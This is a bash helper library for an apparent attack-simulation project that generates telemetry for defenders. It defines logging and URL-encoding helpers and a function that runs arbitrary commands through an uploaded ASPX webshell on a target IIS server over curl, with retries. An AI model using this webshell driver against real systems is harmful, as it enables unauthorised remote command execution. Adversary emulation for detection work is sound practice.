#!/bin/bash
#
# Shared helpers for every simulation phase.
#
# Sourced (not executed) by phases/*.sh. It must stay side-effect free on
# source: only define functions + fall back for env the phase may be run with
# directly (outside run.sh, for debugging a single phase).
#
# Design note: phases are a TELEMETRY GENERATOR, not a real exploit that must
# succeed. Every offensive action is run tolerantly (failure is logged, never
# fatal) so the whole chain keeps producing events on the blue side even if one
# step doesn't land on a given deploy. Machine-readable results a later phase
# needs are written to $OUT/<name>, never returned on stdout (stdout is mixed
# with logging by run.sh's tee).

# ---- paths (default when a phase is run standalone) ------------------------
SIM_ROOT="${SIM_ROOT:-/opt/naust/simulation}"
OUT="${OUT:-$SIM_ROOT/outputs}"
LOGS="${LOGS:-$SIM_ROOT/logs}"
mkdir -p "$OUT" "$LOGS" 2>/dev/null || true

# ---- logging ---------------------------------------------------------------
_ts() { date +'%Y-%m-%d %H:%M:%S'; }
log()   { echo "[$(_ts)] [INFO]  $*"; }
warn()  { echo "[$(_ts)] [WARN]  $*"; }
err()   { echo "[$(_ts)] [ERROR] $*" >&2; }
step()  { echo; echo "===== $* ====="; }

# Run a command, log it, never abort the phase on failure.
run() {
    log "\$ $*"
    "$@" || warn "command exited $? (continuing): $*"
}

# ---- url encoding (the old scripts called a nonexistent 'urlencode') -------
urlenc() {
    local s="$1" o="" c i h
    for (( i=0; i<${#s}; i++ )); do
        c="${s:i:1}"
        case "$c" in
            [a-zA-Z0-9.~_-]) o+="$c" ;;
            *) printf -v h '%%%02X' "'$c"; o+="$h" ;;
        esac
    done
    printf '%s' "$o"
}

# ---- webshell execution ----------------------------------------------------
# Runs a command through the uploaded ASPX webshell on the IIS box and echoes
# the <pre> output. Needs $WEB_HOST and $OUT/webshell_name (written by
# initial_access). Tolerant: a dead shell just logs a warning.
ws_name() { cat "$OUT/webshell_name" 2>/dev/null; }
ws() {
    local cmd="$1" name enc out attempt
    name="$(ws_name)"
    if [ -z "$name" ]; then
        warn "no webshell recorded yet ($OUT/webshell_name); skipping: $cmd"
        return 0
    fi
    enc="$(urlenc "$cmd")"
    log "ws> $cmd"
    # Retry on transient ASP.NET errors (BuildManager recompiling the uploads dir returns a
    # verbose error page instead of the command output).
    for attempt in 1 2 3; do
        out="$(curl -s --max-time 45 "http://${WEB_HOST}/uploads/${name}?cmd=${enc}")" || true
        if ! printf '%s' "$out" | grep -q "System.Web.Compilation.BuildManager"; then
            printf '%s' "$out"
            return 0
        fi
        warn "webshell returned an ASP.NET build error (attempt $attempt/3), retrying"
        sleep 5
    done
    printf '%s' "$out"
    warn "webshell still erroring after retries (continuing)"
}
